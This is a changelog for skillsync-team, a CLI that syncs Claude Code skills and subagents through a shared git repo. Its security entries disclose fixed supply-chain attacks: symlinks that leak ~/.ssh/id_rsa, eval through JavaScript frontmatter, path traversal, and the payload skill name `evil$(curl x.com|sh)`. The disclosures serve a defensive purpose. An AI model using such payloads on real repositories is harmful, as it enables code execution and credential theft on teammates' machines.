# Changelog

All notable changes to `skillsync-team`.

## [3.5.0] - 2026-12-24

> **`skillsync new`: see what the team shared or changed, and select what you want.**

### New

- **`skillsync new`.** It lists the skills and subagents that are new or changed since you last looked, with the person, the date, the purpose, the versions, the number of lines and the commit message. Select items in the menu, or press `d` for the diff.
  - New items that you do not select go on the existing `subscribe` list, so `pull` and the hook leave them out. `--all` shows them again, and `skillsync subscribe <name>` takes one back.
  - Changed items that you do not select stay as they are and show again after their next change.
  - `hooks`, `allowed-tools`, commands that run when the skill loads, scripts, `permissionMode` and `mcpServers` are marked before you install. An item with `hooks` asks for a second confirmation.
  - Items are installed and merged with the code of `pull`. What `pull` holds or refuses cannot be selected.
  - With `--json`, or without a terminal, it only prints. Nothing is installed or recorded.
  - "Since you last looked" is a repo commit, stored as `lastLook` in `config.json`. Without it, everything that differs from your machine is shown.
- **`skillsync link --ask`.** For members with auto-sync who want to select new items themselves. The hook still updates the items you have. It does not install new ones, and prints one line when the list of new items changes: `3 new team skills (deploy-guard, pdf-tables, standup): run skillsync new`.
  - `skillsync link --auto` changes it back. `link` applies the option to a hook that is already installed, and `status` shows the mode.
  - Without `--ask`, the hook works as before. You do not have to do anything.

### Fixed

- **`push`, `pull`, `rollback` and the hook were slow for a skill with many files.** They started one git process per file to read the version you last synced. For a skill with 400 files, a push of one changed file took 18 seconds on a Mac mini and now takes 3 seconds, with 13 git processes instead of 412. Versions 3.3 and 3.4 were equally slow.
- `skillsync diff` ended with an error when you closed the pager before the end of a long diff.
- When two sessions saved `config.json` at the same moment, one could undo the change of the other, such as an item you just turned down.
- The hook used your `subscribe` list from before it got the shared repo. A change you made in those seconds had no effect on that run.

Tests: `tests/new.sh`, `tests/ask.sh`, `tests/speed.sh`.

## [3.4.0] - 2026-12-24

> **No lost changes in the shared repo, and stricter handling of what comes out of it.**

Existing shared repos and configs keep working. Members on 3.3 and 3.4 can use the same repo, but a push from 3.3 can still cause the first two bugs below, so update everyone.

### Fixed: lost changes

- **Two members who pushed at the same moment.** The second push replaced the lines of the first without a message, and a new skill of the first member could disappear from `registry.json`. The second push now starts again on top of the first, with the usual merge check. `remove` stops if a teammate pushed a new version while you confirmed.
- **A push that stopped half way deleted a skill for the team.** If a copy into the clone failed (an unreadable file, a skill folder that is a symlink) or the process was killed, the next push of any other item also sent the deletion. Copies are now complete or not done, and leftovers are set aside.
- **A push that failed blocked every later command.** The commit stayed in the clone, `list` showed the item as shared, and after a teammate's push every `pull` and `push` ended in a merge conflict. A failed push now leaves no commit. Clones that are already blocked recover on the next command; the unsent commits stay on a branch.
- **Updates and `rollback` deleted `.git` and `node_modules` inside a skill, without a backup.** `pull -s` and `rollback` also removed gitignored files such as `.env`. They stay now.
- **An update that was killed left half a skill**, which then looked like your own edit. Updates are now switched in one step. `config.json` and `settings.json` are written the same way.
- **`pull` merged a shared skill into an unrelated local skill** with the same name and version number, with conflict markers. It is held now.
- **Two sessions on one machine** used the clone at the same time. A lock allows one command at a time.
- An item that another session changed while the `pull` menu was open is no longer replaced.

### Fixed: security

- A symlink such as `README.md -> ../../.zshrc` in the shared repo made the next `push` overwrite that file. `skills` as a symlink made `push` delete the local skill. Links in these paths stop the command.
- A merge followed symlinks in the shared copy, so the content of a local file could end up in your skill and in the next push. It also skipped the subagent checks, so a merge could add `permissionMode: bypassPermissions`.
- One refused item stopped the auto-sync hook for all items after it.
- Names and versions from the shared repo could add lines of text to Claude's context through the hook output.

### Fixed: other

- Items with accents in a file name never received updates from the hook.
- `core.autocrlf` and a global gitignore changed or dropped files on push, so the item looked edited and CI refused its checksum.
- `chmod +x` alone was not pushed, and a merge or `rollback` removed the executable bit.
- After `push --pr` was merged, the item kept showing as edited. `rollback` of a teammate's version that you had not pulled could not be pushed.
- `init` with a wrong URL deleted the working clone. `init` that was stopped at the name question could not be run again. Without a terminal it exited with code 0 and did nothing. Switching repos deleted your `ignore` and `excludeSkills` lists.
- The version bump changed indented `version:` and `date:` lines, including text in a description. Dates in `registry.json` and the generated README were wrong or empty.
- A skill folder that is a symlink can be pushed, and stays a symlink after an update.

### Changed

- **The auto-sync hook does not install a skill with new or changed `hooks`.** Use `skillsync pull -s <name>` after you read it. The hook names the `allowed-tools` of new and changed skills. `pull` warns about `hooks`.
- The hook stops after 10 seconds without an answer, and never asks for a password.
- `push` exits with code 1 when one of several items failed.
- Files that a `.gitignore` in the skill excludes are not part of the item. Git never committed them, but they were in the checksum.
- The README is shorter and compares SkillSync with plugin marketplaces.

Test: `tests/safety.sh`.

## [3.3.2] — 2026-12-07

> **`pull` never overwrites edits you have not pushed.**

### Fixed

- **`pull` keeps or merges your unpushed edits instead of replacing them.** Before, `pull` replaced every local item that differed from the shared copy, your own unpushed edits included, and only kept a backup. Run without a terminal (from a Claude Code session) it took them all without asking: one session's pull wiped four skill updates another session had just written. Now, for an item you changed since your last sync: if only you changed it, your copy is kept and one line says to push it; if a teammate changed it too, the two are merged three-way like `push` does (`git merge-file` against the commit you last synced; conflicts are left as markers, with your pre-merge copy backed up); if no common version is known, it is held with a note. `skillsync pull -s <item>` still takes the shared copy over yours. The auto-sync hook already left edited items alone. Test: `tests/keep-local.sh`.

## [3.3.1] — 2026-11-13

> **Updates that undo your change are held.**

### Fixed

- **`pull` and the auto-sync hook hold an update that drops your last change to an item.** That happens when a teammate pushes from a copy older than your change, with SkillSync before 3.3.0 or with `push --overwrite`. The update is not installed and one line names the item, who pushed it and the date of your change. `skillsync pull -s <item>` takes it anyway. Your change is your newest commit to the item, found by your git email. `version:` and `date:` lines are ignored. A teammate who rewrote the lines you changed, or deleted a file you only edited, did that on purpose and is not held.

## [3.3.0] — 2026-11-12

> **Push and pull from search, merge on push, plugin marketplace, pull requests, safer auto-sync.**

### New

- **Actions in `skillsync search`.** Select a result to Push, Pull (your copy is backed up first), or Show diff. Local items that were never shared show as "not shared" and offer Push. In a terminal, `skillsync search <query>` opens the same menu. Interactive search pulls the shared repo first.
- **Three-way merge on push.** When the shared version changed since you last synced an item, `push` offers merge, show what they changed, diff, overwrite or skip. Merge uses `git merge-file` against the commit you last synced, carries deletions from either side, keeps your copy of a binary file both sides changed, and shows the result before it pushes. Conflicts are written as markers into your local copy and nothing is pushed; `push` refuses files with markers and does not ask to merge again after you fix them. Non-interactive pushes stop with an error; `--overwrite` replaces their version. The synced commit per item is in `config.json` under `bases`.
- **Plugin marketplace.** Every write to the shared repo also writes `.claude-plugin/marketplace.json`, with one plugin at the repo root. Install with `/plugin marketplace add` and `/plugin install`.
- **`push --pr`.** Commits to a new branch, pushes it, and opens a pull request with `gh` (or prints the compare URL).
- **`skillsync subscribe`.** Choose which shared items `pull` and the hook install on this machine.
- **`skillsync log <item>` and `skillsync rollback <item> [version|commit]`.**
- **The auto-sync hook says what changed**, for example `[SkillSync] bob updated deploy-check 1.2.0 → 1.3.0`.

### Changed

- **The auto-sync hook runs `skillsync hook-pull`.** It no longer overwrites items with local edits, applies the subagent validation and repo policy, records merge bases, and skips unsubscribed items. Run `skillsync link` again to install the new hook.
- **`push --all` pushes only items that are already shared.** Add `--new` to also publish never-shared items.
- **`archive` is local.** The shared copy stays (use `remove` to delete it for everyone). Archive unsubscribes the item on this machine; `unarchive` subscribes it again. `archive -m` is removed.
- **Search embeddings are cached locally** in `~/.skillsync/search-cache.json` and rebuilt when a description changes. `registry.json` no longer stores them (existing ones are removed on the next write), so diffs stay small and search no longer leaves the clone with uncommitted changes. Lexical matches now require every query word; the semantic model fills the rest.
- **`init` makes no commit.** Members are recorded on their first push.

### Fixed

- A rejected push (a teammate pushed first) is replayed on top of the remote and sent again. Commits left over from an earlier failed push are sent by the next `push`.
- `remove` read the registry before it pulled, so it could drop a teammate's newly pushed item.
- `pull` and `push` now delete files that were deleted on the other side. Before, deleted files stayed.
- A member without push rights was left one commit ahead after `init`, and every later pull failed.
- The merge-conflict hint pointed to `push --force`; it is `push --overwrite`.

## [3.2.0] — 2026-11-05

> **Subagents, read-only CI mode, repo policy, ignore.**

### New: subagents

`~/.claude/agents/<name>.md` files sync like skills. Address them as `agent:<name>` in `push`, `pull -s`, `list`, `status`, `diff`, `remove`, `archive`, `unarchive`, `search` and tab completion. `pull` gets skills and subagents. The shared repo stores them in `agents/<name>.md`, and `registry.json` has a new `agents` section with the same metadata as skills. `push` checks for frontmatter, `name` equal to the file name, and a non-empty `description`.

`push` and `pull` refuse a subagent with `hooks`, `mcpServers`, or a `permissionMode` other than `default`/`plan`, because these run commands or skip permission prompts on every machine that pulls it. The repo policy can allow them with `allowFields`.

### New: `skillsync pull --ci`

Read-only and non-interactive. Config from `SKILLSYNC_REPO`, `SKILLSYNC_TOKEN` and `SKILLSYNC_ONLY`. Shallow fetch, `--ref <sha|tag>` for reproducible runs, `--into <dir>`. Prints the commit SHA and one line per item. Fails with a non-zero exit before it writes anything on an auth, network, missing-item, checksum or policy problem. The token goes to git as an HTTP header in environment variables and is redacted from all output. When `CI=true`, `push`, `remove`, `archive`, `unarchive`, `link`, `unlink`, `init` and `ignore` refuse to run.

### New: `skillsync.policy.json`

Optional, at the root of the shared repo: `{"agents": {"allowedTools": [], "deniedTools": [], "allowFields": []}}` with `*` wildcards. `push` refuses a subagent that breaks it and names the tool; `--force` does not bypass it. A subagent without `tools` inherits every tool, so it is refused when the policy limits tools. `pull` and `pull --ci` check the policy too.

### New: `skillsync ignore`

Same picker as `skillsync push`. Checked items are hidden from the push picker and from `push --all` on this machine. `--list`, `--remove <item>`, or pass names directly. Naming an item in `skillsync push <name>` still pushes it.

### Changed

- The auto-sync hook also copies subagents (never ones with `hooks`, `mcpServers` or `permissionMode`). Run `skillsync link` again to update an installed hook.
- Bash completion handles the `:` in `agent:<name>`. Re-run `eval "$(skillsync completion bash)"`.
- Skill commands are unchanged. A scripted run of every skill command gives the same output as 3.1.3.

## [3.1.3] — 2026-06-09

> **Security.**

### Fixed: local file disclosure via symlinks in shared skills

Skills are copied between `~/.claude/skills/` and the shared repo with `fs.copy`, which previously dereferenced symlinks. A malicious skill in the shared repo could ship a symlink (for example `leaked.txt` pointing at `~/.ssh/id_rsa`); on `skillsync pull` the link's target content was copied into the local skill, and on push it could be written back into the shared repo. SkillSync now refuses to copy any skill tree containing a symlink (both pull and push), `pull` skips a tampered skill and warns instead of aborting, and the auto-sync hook runs `rsync --no-links`. Re-run `skillsync link` to update an already-installed hook.

## [3.1.2] — 2026-06-09

> **Security.**

### Fixed: arbitrary code execution via skill frontmatter

`gray-matter` ships a `javascript` engine that runs `eval()` on any SKILL.md whose frontmatter opens with `---js`. Skills are pulled from a shared repo that SkillSync treats as untrusted, so a malicious skill could run arbitrary code on a teammate's machine the moment it was parsed (during `skillsync list`, `status`, `search`, or `push`). Frontmatter parsing now allows YAML/JSON only and rejects JavaScript. A skill with unparseable frontmatter is flagged and skipped instead of crashing the command.

## [3.1.1] — 2026-05-17

- **`skillsync version`** (alias `v`) and lowercase **`-v`** flag — quick ways to print the installed version. `--version` and `-V` continue to work.

## [3.1.0] — 2026-05-17

> **Discoverability.**

### New: `skillsync search`

Find the skill you forgot you had. Two modes:

```bash
skillsync search                          # interactive search bar (type-as-you-go)
skillsync search "rate limiting on APIs"  # batch mode, top 8 by relevance
```

- **True semantic search** — "scraper" matches "data extraction", "rate limiting" matches "throttling". Powered by `Xenova/all-MiniLM-L6-v2` (384-dim sentence embeddings).
- **Runs offline** — local ONNX model via `@huggingface/transformers`. No API key, no network at search time.
- **Hybrid scoring** — exact substring matches return in ~30ms (lexical pre-filter). Fuzzy queries fall through to semantic in ~150ms (with model cached).
- **Embeddings ride along in `registry.json`** — computed at push time, shared with the team. New `descriptionEmbedding` field per skill (384 floats).
- **Lazy migration** — skills pushed before 3.1 have no embedding. First `skillsync search` generates them on-the-fly and persists them.
- **Quality**: 8/10 on typical short-description queries. STSb benchmark ~83 spearman.

### Why it matters

Your team's shared repo grows. You forget which teammate pushed the helpful caching skill, or whether anyone has built a Stripe utility yet. `skillsync search` makes that searchable by meaning, not just by remembering names.

### Trade-offs

- First-ever invocation downloads the ~25MB model from HuggingFace CDN (~10s on broadband). Cached locally after.
- Adds `@huggingface/transformers` and ONNX runtime to the install (~15MB).
- `package.json` description and `files` array updated.

### Upgrade

```bash
skillsync update
# or
npm install -g skillsync-team@latest
```

No data migration needed — existing registries work, new embeddings generate on first search.

---

## [3.0.0] — 2026-05-13

> **Lifecycle, security, and ergonomics.**

### New: archive & restore

The headline feature. Every team's skills directory eventually gets cluttered. You don't want to delete a skill — you might need it again — but you don't want it polluting Claude's context either.

```bash
skillsync archive          # picker → drop from shared repo + deactivate locally + preserve in archive
skillsync unarchive        # picker → bring it back when you need it
skillsync archived         # see what's in your archive
```

- Drops the skill from the shared repo + `registry.json`
- Moves your local copy out of `~/.claude/skills/` into `~/.skillsync/archive/` (Claude Code stops loading it)
- Preserves files with metadata (`archivedAt`, `archivedBy`, `lastVersion`, `reason`, `wasShared`)
- Restoration is one command — files move back to the active skills dir, metadata is cleaned out
- `--all`, `--reason "<msg>"`, `-m "<commit>"`, batched commits per run

### New: tab completion (bash / zsh / fish)

```bash
echo 'eval "$(skillsync completion zsh)"' >> ~/.zshrc
```

Then `<TAB>` after `skillsync push`, `archive`, `unarchive`, `remove`, `diff`, or `pull -s` autocompletes to live skill names. Names come from your filesystem + registry, so they stay in sync as you push/pull/archive.

40ms latency per completion. Safe-by-default — completion output is filtered to shell-safe names only.

### New: `skillsync diff <skill>`

See exactly what would change before you push or pull. Side-by-side git diff between your local skill and the shared repo version. `--pull` flips direction.

### Quality of life

- **Pickers now default unchecked.** Push and pull no longer pre-select anything. You actively pick what to act on. Safer; one less accidental push.
- **Recency-sorted pickers.** Skills sort by filesystem birth time (with mtime fallback), newest first. The ones you just edited float to the top — no more hunting alphabetically.
- **Validation on push.** Refuses skills with malformed YAML frontmatter, empty `description:`, or no `SKILL.md`. Warnings for soft issues (frontmatter `name:` doesn't match dir, invalid semver). One bad push can't break everyone's pull.
- **Outdated-version banner.** Every command (except `update` itself) prints a one-line nudge when a newer SkillSync is on npm. Cached 24h.
- **"Archived" section** in `skillsync list` so your archive stays discoverable.

### Security

Two RCE-class vulnerabilities found and fixed during a pre-release audit. Both were supply-chain attacks via the shared skills repo. Disclosed for transparency.

- **bash tab-completion command-substitution (high).** `compgen -W` expands `$(...)` in candidate strings. A malicious skill named `evil$(curl x.com|sh)` would execute on TAB. **Fixed**: `__complete` output is filtered to `[a-zA-Z0-9_][a-zA-Z0-9_.-]*`, and the bash completion script switched to a `read`-based loop that never re-evaluates candidates.
- **Path traversal via registry keys (high).** A crafted `registry.json` key like `"../hooks"` could overwrite arbitrary files under `~/.claude/` on pull (e.g., `~/.claude/hooks/skillsync-auto-pull.sh`, `~/.claude/settings.json`). **Fixed**: 4-layer validation — helper boundary (`copySkillToRepo`/`copySkillFromRepo`/`backupSkill`), registry iteration filter (skip + warn on bad keys), entry-point checks in push/remove/diff, completion output filter.

`npm audit`: 0 vulnerabilities. No `eval`, no `shell: true`, all subprocess args hardcoded.

### Breaking changes

- **Picker default is now unchecked.** If you relied on hitting enter to push everything, use `skillsync push --all` instead.
- **Tab completion only shows shell-safe names** (`[a-zA-Z0-9_.-]+`). Skills with `$`, backticks, spaces, etc. still work if typed manually but won't autocomplete. Consider renaming for consistency.

### Upgrade

```bash
skillsync update
# or
npm install -g skillsync-team@latest
```

No data migration needed. Skills, registry, config, and auto-sync hook all carry forward.

---

## [2.1.3] — 2026-05-09

- Push picker now defaults all candidates **unchecked** (was pre-selecting changed skills, which made hitting enter accidentally push everything).

## [2.1.2] — 2026-05-09

- Push picker now hides skills that are already in sync — only shows new + locally-changed.
- Cleaner "Nothing to push" message when there's nothing pushable.

## [2.1.1] — 2026-05-09

- README clarifications around the picker UX and conflict handling.

## [2.1.0] — 2026-05-09

- **`skillsync update`** — self-update command. Checks npm for the latest version and runs the install for you. `--check` to just check.

## [2.0.0] — 2026-05-09

- **Interactive picker for `skillsync push`** — run with no arguments and get a checkbox list of pushable skills. Space to toggle, enter to push them all in a batched commit.
- **Interactive picker for `skillsync pull`** — same UX in reverse for incoming skills.
- **Auto version bump on push** — when content changed but `version:` didn't, SkillSync bumps the frontmatter (default patch) and refreshes `date:`. No more registries full of `v0.0.0`.
- `--all` flag on push and pull for non-interactive use.
- `--bump <patch|minor|major|none>` to control the auto-bump level.
- **Security**: upgraded `simple-git` past two critical RCE CVEs (advisory GHSA-r275-fr43-pm7q, GHSA-hffm-xvc3-vprc).

## [1.x]

Initial public release. Push/pull/list/status/team/link/unlink/remove + auto-sync hook.
